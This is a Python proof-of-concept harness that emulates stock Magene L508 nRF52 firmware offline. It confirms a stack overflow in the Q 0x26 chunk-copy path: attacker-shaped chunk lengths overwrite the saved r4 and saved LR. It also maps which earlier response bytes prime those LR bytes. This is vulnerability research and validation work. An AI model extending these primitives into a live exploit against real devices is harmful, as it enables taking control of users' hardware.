#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
poc_nrf_q26.py — offline validation harness for the suspected Q 0x26 chunk-copy
bounds bug in the stock Magene L508 nRF52832 application (firmware 0.116).

STRICTLY OFFLINE. No BLE, no hardware, no live device is accessed. This harness
loads the real application code bytes from the stock binary at their
0x26000-based flash addresses into the Unicorn CPU emulator and drives the
already-decompiled functions with attacker-shaped RAM contents. It demonstrates
memory-safety behaviour only; it never constructs a usable return address or
any other weaponized primitive.

Artifacts consumed (read-only):
  - stock_firmware/nrf52/L508_NRF52832_S313_APP.bin   (base 0x26000)
  - decompilation/nrf52/thumb.txt, L508.c, functions.tsv  (reference only)

What is DIRECTLY EMULATED (real code bytes from the stock binary):
  - block_copy    @ 0x26464   (the memcpy-style primitive used by both paths)
  - clear_bytes   @ 0x26496
  - FUN_00030390  @ 0x30390   (Q 0x26 chunk copy: request+11 -> 0x20006804)
  - FUN_0002ff48  @ 0x2ff48   (MG 0x04 frame builder; stack copy sp+8 <- 0x20006804)
  - FUN_000339e4  @ 0x339e4   (response builder; Q 0x22 / Q 0x2b branches)
  - FUN_000303dc  @ 0x303dc   (node-info copy 0x200067f0 -> stack)

What is STUBBED / MODELED (documented inline):
  - FUN_0002d940  @ 0x2d940   (FDS record 6 read) — stubbed to return a chosen
                 24-bit value; the real function is a full FDS/SoftDevice chain
                 that cannot be emulated offline without the SoftDevice.
  - FUN_0002f17c  @ 0x2f17c   (BLE response send) — never reached; emulation
                 stops immediately before it.
  - Q 0x22 node-info SOURCE (0x200067f0) is modeled: AT 0x00 / FUN_00030360
                 (0x30360) copies 10 bytes from the AT32 node-info frame into
                 0x200067f0; here we write those 10 bytes directly and say so.

Deterministic output (no randomness, no time dependence).

Usage:
    .venv-emu/bin/python tools/poc_nrf_q26.py
"""

import os
import struct
import sys

from unicorn import (
    Uc, UC_ARCH_ARM, UC_MODE_THUMB, UC_MODE_MCLASS, UC_HOOK_CODE, UC_PROT_ALL,
)
from unicorn.arm_const import (
    UC_ARM_REG_R0, UC_ARM_REG_R1, UC_ARM_REG_R2, UC_ARM_REG_R3,
    UC_ARM_REG_R4, UC_ARM_REG_R5, UC_ARM_REG_R6, UC_ARM_REG_R7,
    UC_ARM_REG_R8, UC_ARM_REG_R9, UC_ARM_REG_R10, UC_ARM_REG_R11,
    UC_ARM_REG_R12, UC_ARM_REG_SP, UC_ARM_REG_LR, UC_ARM_REG_PC,
    UC_CPU_ARM_CORTEX_M4,
)

# ---------------------------------------------------------------------------
# Addresses (all verified against the literal pools in the stock binary)
# ---------------------------------------------------------------------------
BASE        = 0x00026000            # app flash base (link address)
APP_BIN     = "stock_firmware/nrf52/L508_NRF52832_S313_APP.bin"

BLOCK_COPY  = 0x00026464            # void block_copy(dst, src, len)
CLEAR_BYTES = 0x00026496            # void clear_bytes(dst, len)

F_CHUNK     = 0x00030390            # FUN_00030390  (Q 0x26 chunk copy)
F_FRAME     = 0x0002ff48            # FUN_0002ff48  (MG 0x04 frame builder)
F_RESP      = 0x000339e4            # FUN_000339e4  (response builder)
F_NODECOPY  = 0x000303dc            # FUN_000303dc  (node-info copy)
F_FDSREAD   = 0x0002d940            # FUN_0002d940  (FDS record 6 read; stubbed)

# RAM addresses (DAT_* literal values)
REQ_BUF     = 0x20007320            # request buffer, 0xfe bytes (DAT_0003035c)
RESP_BUF    = 0x2000741e            # response buffer start   (DAT_00030238)
CHUNK_HDR   = 0x200067fc            # chunk header (DAT_0002ffc4 / DAT_000303b8)
                                    #   +0 chunk_len u16, +2 pkt_idx u16, +4 byte counter u32
DATA_AREA   = 0x20006804            # chunk data area, 0x100 bytes (CHUNK_HDR+8)
NODE_INFO   = 0x200067f0            # node info, 10 bytes (DAT_0003037c / DAT_000303ec)
NEXT_BUF    = 0x20006904            # buffer following the data area (DAT_00030048)

# Emulation regions
RAM_START   = 0x20000000
RAM_END     = 0x20008000
FLASH_END   = 0x00036000

STACK_TOP   = 0x20007900            # FUN_0002ff48: SP=STACK_TOP
                                    #   push{r4,lr} -> saved r4 @STACK_TOP-8, lr @STACK_TOP-4
                                    #   sub sp,#0x100 -> frame base @STACK_TOP-0x108

# ---------------------------------------------------------------------------

class Emu:
    """Thin Unicorn wrapper: load app, run until a stop address, optional stubs."""

    def __init__(self):
        self.uc = Uc(UC_ARCH_ARM, UC_MODE_THUMB | UC_MODE_MCLASS)
        self.uc.ctl_set_cpu_model(UC_CPU_ARM_CORTEX_M4)
        self.uc.mem_map(RAM_START, RAM_END - RAM_START, UC_PROT_ALL)
        self.uc.mem_map(BASE, FLASH_END - BASE, UC_PROT_ALL)

        with open(APP_BIN, "rb") as fh:
            blob = fh.read()
        if len(blob) > FLASH_END - BASE:
            raise SystemExit("app binary larger than mapped flash")
        self.uc.mem_write(BASE, blob)

        self.stops = set()          # PC addresses that end emulation
        self.stubs = {}             # PC -> callable(uc) that rewrites state/PC
        self.steps = 0

        self.uc.hook_add(UC_HOOK_CODE, self._code_hook)

    def _code_hook(self, uc, address, size, user_data):
        self.steps += 1
        address &= ~1              # normalize Thumb bit (hook reports even addr)
        if address in self.stubs:
            self.stubs[address](uc)
            return
        if address in self.stops:
            uc.emu_stop()

    def reset_ram(self, fill=0x00):
        self.uc.mem_write(RAM_START, bytes([fill]) * (RAM_END - RAM_START))

    def reg(self, r, v):
        self.uc.reg_write(r, v)

    def pc(self):
        return self.uc.reg_read(UC_ARM_REG_PC) & ~1

    def run(self, start, stop, max_steps=200000):
        self.stops = {stop}
        self.steps = 0
        self.uc.reg_write(UC_ARM_REG_PC, start | 1)   # Thumb bit
        try:
            self.uc.emu_start(start | 1, 0, count=max_steps)
        except Exception as e:  # pragma: no cover
            print("  [emulation error] %s" % e)
        return self.pc() & ~1

    def mem(self, addr, n):
        return bytes(self.uc.mem_read(addr, n))

    def write(self, addr, data):
        self.uc.mem_write(addr, data)


# ---------------------------------------------------------------------------
# Stubs
# ---------------------------------------------------------------------------

def make_stub_return_value(emu, value, reg=UC_ARM_REG_R0):
    """Build a stub that sets `reg`=value and 'returns' via LR (Cortex-M)."""
    def stub(uc):
        uc.reg_write(reg, value)
        lr = uc.reg_read(UC_ARM_REG_LR)
        uc.reg_write(UC_ARM_REG_PC, lr | 1)   # keep Thumb bit; fetch at LR&~1
    return stub


# ---------------------------------------------------------------------------
# Part 0 — block_copy primitive fidelity (direct emulation of 0x26464)
# ---------------------------------------------------------------------------

def demo_block_copy(emu):
    print("=" * 78)
    print("PART 0 — block_copy (0x26464) primitive: copies exactly `len` bytes")
    print("=" * 78)
    emu.reset_ram(0x00)
    src = 0x20007000
    dst = 0x20007100
    src_data = bytes((0xA0 + (i & 0x0F)) for i in range(20))
    emu.write(src, src_data)
    emu.reg(UC_ARM_REG_R0, dst)
    emu.reg(UC_ARM_REG_R1, src)
    emu.reg(UC_ARM_REG_R2, 20)
    emu.reg(UC_ARM_REG_LR, 0x20006000 | 1)   # fake return (never taken; we stop)
    emu.run(BLOCK_COPY, 0x20006000)
    got = emu.mem(dst, 24)
    print("  src        : %s" % src_data.hex(" "))
    print("  dst[0..19] : %s" % got[:20].hex(" "))
    print("  dst[20..23]: %s (must be untouched 00 00 00 00)" % got[20:].hex(" "))
    assert got[:20] == src_data and got[20:] == b"\x00\x00\x00\x00"
    print("  OK: 20 bytes copied exactly, no under/over-copy.\n")


# ---------------------------------------------------------------------------
# Part 1 — Q 0x26 chunk copy (FUN_00030390, real code)
# ---------------------------------------------------------------------------

def demo_q26_chunk_copy(emu, chunk_len=256):
    print("=" * 78)
    print("PART 1 — Q 0x26 chunk copy: FUN_00030390 (0x30390), chunk_len=%d" % chunk_len)
    print("=" * 78)
    emu.reset_ram(0x00)

    # Model the request that FUN_00030280 already copied into 0x20007320.
    req = bytearray(0xfe)
    req[0] = 0x51          # 'Q'
    req[1] = 0x26          # sub-command 0x26
    req[2] = (11 + chunk_len) & 0xFF   # len lo (informational)
    req[3] = ((11 + chunk_len) >> 8) & 0xFF
    req[4] = 0x01          # node selector
    req[5] = 0x33
    req[6] = 0x00
    req[7] = 0x00          # pkt_idx lo
    req[8] = 0x01          # pkt_idx hi
    req[9]  = chunk_len & 0xFF   # chunk_len lo
    req[10] = (chunk_len >> 8) & 0xFF
    for i in range(11, 0xfe):
        req[i] = i & 0xFF       # attacker-controlled data pattern
    emu.write(REQ_BUF, bytes(req))

    # Model the stale response buffer from the previous Q 0x22 / Q 0x2b.
    resp = bytes(0xE0 | (i & 0x0F) for i in range(0x20))
    emu.write(RESP_BUF, resp)

    # Pre-fill chunk header with sentinels to prove it is overwritten.
    emu.write(CHUNK_HDR, b"\x00\x00\x00\x00\x00\x00\x00\x00")

    # r0 = request + 7 (FUN_00030280 passes r4+7 to FUN_00030390)
    emu.reg(UC_ARM_REG_R0, REQ_BUF + 7)
    emu.reg(UC_ARM_REG_SP, STACK_TOP)
    emu.reg(UC_ARM_REG_LR, 0xDEADBEEF)
    end_pc = emu.run(F_CHUNK, 0x000303ac)   # stop at `pop.w {r4,lr}` (0x303ac)

    print("  stopped at 0x%08x (expected 0x303ac = pop.w)" % end_pc)

    hdr = emu.mem(CHUNK_HDR, 8)
    chunk_len_r  = struct.unpack("<H", hdr[0:2])[0]
    pkt_idx_r    = struct.unpack("<H", hdr[2:4])[0]
    counter_r    = struct.unpack("<I", hdr[4:8])[0]
    print("  0x200067fc chunk_len = 0x%04x (%d)" % (chunk_len_r, chunk_len_r))
    print("  0x200067fe pkt_idx   = 0x%04x (%d)" % (pkt_idx_r, pkt_idx_r))
    print("  0x20006800 counter   = 0x%08x (accumulates +chunk_len)" % counter_r)
    assert chunk_len_r == chunk_len and pkt_idx_r == 0x0100
    assert counter_r == chunk_len

    # Data area: 0x100 bytes at 0x20006804.
    data = emu.mem(DATA_AREA, 0x100)
    # bytes 0..242 come from request[11..253] (0x2000732b..0x2000741d)
    expect_req = bytes(req[11:11 + 243])
    print("  data[0..242]  == request[11..253] : %s" % (data[:243] == expect_req))
    # bytes 243..255 come from the response buffer 0x2000741e..0x2000742a
    print("  data[243..255]== response[0..12]   : %s" %
          (data[243:256] == resp[0:13]))
    print("  data[243..255] = %s" % data[243:256].hex(" "))
    print("  response[0..12]= %s" % resp[0:13].hex(" "))
    assert data[:243] == expect_req
    assert data[243:256] == resp[0:13]

    # The 0x100-byte data area is exactly filled; the next buffer is untouched.
    nextb = emu.mem(NEXT_BUF, 4)
    print("  next buffer 0x20006904 = %s (must be untouched)" % nextb.hex(" "))
    assert nextb == b"\x00\x00\x00\x00"

    # Save the data area + response for the saved-LR mapping in Part 3/4.
    return bytes(data), resp


# ---------------------------------------------------------------------------
# Part 2 — FUN_0002ff48 stack copy (MG 0x04 frame builder, real code)
# ---------------------------------------------------------------------------

def demo_frame_builder_overflow(emu, chunk_len):
    print("-" * 78)
    print("  chunk_len = %d (0x%03x)" % (chunk_len, chunk_len))
    emu.reset_ram(0x00)

    # Prime the chunk header + data area as the Q 0x26 path left them.
    emu.write(CHUNK_HDR, struct.pack("<HHI", chunk_len, 0x0100, chunk_len))
    data = bytes((i & 0xFF) for i in range(0x100))
    emu.write(DATA_AREA, data)

    # Stack: saved r4 @ STACK_TOP-8, saved LR @ STACK_TOP-4 (before `push`).
    saved_r4 = struct.pack("<I", 0x11223344)
    saved_lr = struct.pack("<I", 0xAABBCCDD)
    emu.write(STACK_TOP - 8, saved_r4 + saved_lr)

    # The push saves r4/lr into those slots; set them to the sentinels.
    emu.reg(UC_ARM_REG_R4, 0x11223344)
    emu.reg(UC_ARM_REG_LR, 0xAABBCCDD)
    emu.reg(UC_ARM_REG_SP, STACK_TOP)
    end_pc = emu.run(F_FRAME, 0x0002ff92)   # stop right after `bl block_copy`

    frame_base = STACK_TOP - 0x108
    r4_slot = frame_base + 0x100            # 0x200078f8
    lr_slot = frame_base + 0x104            # 0x200078fc

    r4_bytes = emu.mem(r4_slot, 4)
    lr_bytes = emu.mem(lr_slot, 4)
    print("  stopped at 0x%08x (expected 0x2ff92)" % end_pc)
    print("  frame base  = 0x%08x ; header occupies [base+0..7]" % frame_base)
    print("  saved r4 @ 0x%08x = %s" % (r4_slot, r4_bytes.hex(" ")))
    print("  saved LR @ 0x%08x = %s" % (lr_slot, lr_bytes.hex(" ")))

    # Which data bytes landed in the saved r4 / LR slots?
    first_over = 0x100 - 8                # dst offset (sp+8) that reaches frame end
    r4_off = [first_over + i for i in range(4)]      # 248..251
    lr_off = [first_over + 4 + i for i in range(4)]  # 252..255
    print("  data offsets -> saved r4: %s" % r4_off)
    print("  data offsets -> saved LR: %s" % lr_off)
    for i, off in enumerate(r4_off):
        expect = data[off] if off < chunk_len else 0
        print("    saved r4[%d] = %02x (data[%d]=%02x, overwritten=%s)"
              % (i, r4_bytes[i], off, data[off], off < chunk_len))
    for i, off in enumerate(lr_off):
        expect = data[off] if off < chunk_len else 0
        print("    saved LR[%d] = %02x (data[%d]=%02x, overwritten=%s)"
              % (i, lr_bytes[i], off, data[off], off < chunk_len))

    # Deterministic assertions for the two headline lengths.
    if chunk_len == 253:
        assert r4_bytes == bytes(data[248:252])
        assert lr_bytes[0] == data[252]
        assert lr_bytes[1:] == b"\xcc\xbb\xaa"      # remaining sentinel bytes
        print("  => chunk_len=253 overwrites saved r4 fully + saved LR byte 0 only")
    if chunk_len == 256:
        assert r4_bytes == bytes(data[248:252])
        assert lr_bytes == bytes(data[252:256])
        print("  => chunk_len=256 overwrites saved r4 + all 4 saved LR bytes")
    print("")
    return r4_bytes, lr_bytes


def demo_frame_builder(emu):
    print("=" * 78)
    print("PART 2 — FUN_0002ff48 (0x2ff48) stack overflow: sub sp,#0x100, "
          "block_copy(sp+8, 0x20006804, chunk_len)")
    print("=" * 78)
    print("  saved r4 @ frame_base+0x100, saved LR @ frame_base+0x104")
    for cl in (248, 249, 253, 256):
        demo_frame_builder_overflow(emu, cl)


# ---------------------------------------------------------------------------
# Part 3 — response-buffer priming: Q 0x22 (node info) and Q 0x2b (FDS rec 6)
# ---------------------------------------------------------------------------

def demo_response_prime_q22(emu):
    print("=" * 78)
    print("PART 3a — Q 0x22 node 1 response priming (FUN_000339e4 @ 0x339e4)")
    print("=" * 78)
    emu.reset_ram(0x00)

    # MODEL the node-info source. Real path: AT 0x00 -> FUN_00030360 (0x30360)
    # copies 10 bytes (AT32 node frame offset 5..14) into 0x200067f0.
    node = bytes((0x10 + i) & 0xFF for i in range(10))   # 0x10..0x19
    emu.write(NODE_INFO, node)
    print("  MODEL: 0x200067f0 node_info (AT 0x00 -> FUN_00030360) = %s"
          % node.hex(" "))

    # Request as copied by FUN_00030280: 'Q' 0x22 len node=0x01 0x33 0x00
    req = bytearray(0xfe)
    req[0] = 0x51; req[1] = 0x22; req[2] = 0x05; req[3] = 0x00
    req[4] = 0x01; req[5] = 0x33; req[6] = 0x00
    emu.write(REQ_BUF, bytes(req))

    emu.reg(UC_ARM_REG_SP, 0x20007c00)
    end_pc = emu.run(F_RESP, 0x00033b36)   # stop before `bl FUN_0002f17c` (send)

    resp = emu.mem(RESP_BUF, 17)
    print("  stopped at 0x%08x (expected 0x33b36)" % end_pc)
    print("  response[8..16] = %s" % resp[8:17].hex(" "))
    # FUN_000339e4 Q 0x22 node 1 writes response[8..16] =
    #   [node[0], node[2], node[3], node[4], node[5], node[6], node[7], node[8], 0x00]
    # (node[1] and node[9] are not emitted; byte 16 is a hard-coded 0 via r8)
    expect = bytes([node[0], node[2], node[3], node[4], node[5],
                    node[6], node[7], node[8], 0x00])
    print("  expected         = %s" % expect.hex(" "))
    assert resp[8:17] == expect

    # Mapping to saved LR (see Part 2): saved LR byte i <- data[252+i]
    # and data[252+i] <- response[9+i] (over-read source 0x20007427+i).
    print("  => response[9..12] (0x20007427..0x2000742a) = %s" %
          resp[9:13].hex(" "))
    print("     maps to saved LR bytes 0..3 = %s" %
          resp[9:13].hex(" "))
    return resp[9:13]


def demo_response_prime_q2b(emu, fds_value=0x123456):
    print("=" * 78)
    print("PART 3b — Q 0x2B FDS record 6 response priming (FUN_000339e4 @ 0x339e4)")
    print("=" * 78)
    emu.reset_ram(0x00)

    # STUB FUN_0002d940 (FDS record 6 read) to return a chosen 24-bit value.
    emu.stubs[F_FDSREAD] = make_stub_return_value(emu, fds_value & 0xFFFFFF)

    req = bytearray(0xfe)
    req[0] = 0x51; req[1] = 0x2b; req[2] = 0x03; req[3] = 0x00
    emu.write(REQ_BUF, bytes(req))

    emu.reg(UC_ARM_REG_SP, 0x20007c00)
    end_pc = emu.run(F_RESP, 0x00033b36)

    resp = emu.mem(RESP_BUF, 17)
    print("  MODEL+STUB: FUN_0002d940 returns 0x%06x" % (fds_value & 0xFFFFFF))
    print("  stopped at 0x%08x (expected 0x33b36)" % end_pc)
    print("  response[8..10] = %s" % resp[8:11].hex(" "))
    hi = (fds_value >> 16) & 0xFF
    lo = fds_value & 0xFF
    flag = 1 if (fds_value & 0xFF00) > 8 else 0
    expect = bytes([hi, lo, flag])
    print("  expected        = %s  (hi, lo, mid-flag)" % expect.hex(" "))
    assert resp[8:11] == expect

    print("  => response[9..10] map to saved LR bytes 0..1 = %s" %
          resp[9:11].hex(" "))
    print("     response[11..12] are NOT written by Q 0x2B (stale/0x00 here): %s"
          % resp[11:13].hex(" "))
    return resp[9:13]


# ---------------------------------------------------------------------------

def main():
    print("poc_nrf_q26.py — offline Unicorn harness (stock L508 app 0.116, base 0x26000)")
    print("app binary: %s (%d bytes)" %
          (APP_BIN, os.path.getsize(APP_BIN)))
    print()

    emu = Emu()
    demo_block_copy(emu)
    demo_q26_chunk_copy(emu, chunk_len=256)
    demo_frame_builder(emu)
    demo_response_prime_q22(emu)
    demo_response_prime_q2b(emu)

    print("=" * 78)
    print("SUMMARY (deterministic, offline)")
    print("=" * 78)
    print("""
  * Q 0x26 (FUN_00030390) copies chunk_len bytes request+11 -> 0x20006804
    with no bound on chunk_len (16-bit, attacker-controlled @ request[9..10]).
  * chunk_len=256 exactly fills the 0x100-byte data area 0x20006804..0x20006903
    and does NOT touch the next buffer at 0x20006904.
  * FUN_0002ff48 then copies chunk_len bytes 0x20006804 -> sp+8 into a 0x100
    stack frame, so the SAME chunk_len that fits the BSS buffer overflows the
    stack: chunk_len=249 reaches saved r4, 253 reaches saved LR byte 0,
    256 overwrites saved r4 + all 4 saved LR bytes.
  * The saved-LR bytes originate from data-area offsets 252..255, which the
    Q 0x26 over-read sources from response-buffer offsets 9..12 (0x20007427+).
  * Q 0x22 node 1 primes response[9..12] with node_info[2..5]; Q 0x2B primes
    response[9..10] with FDS record 6 (low byte + mid-byte flag) only.
""")
    print("All assertions passed.")


if __name__ == "__main__":
    main()
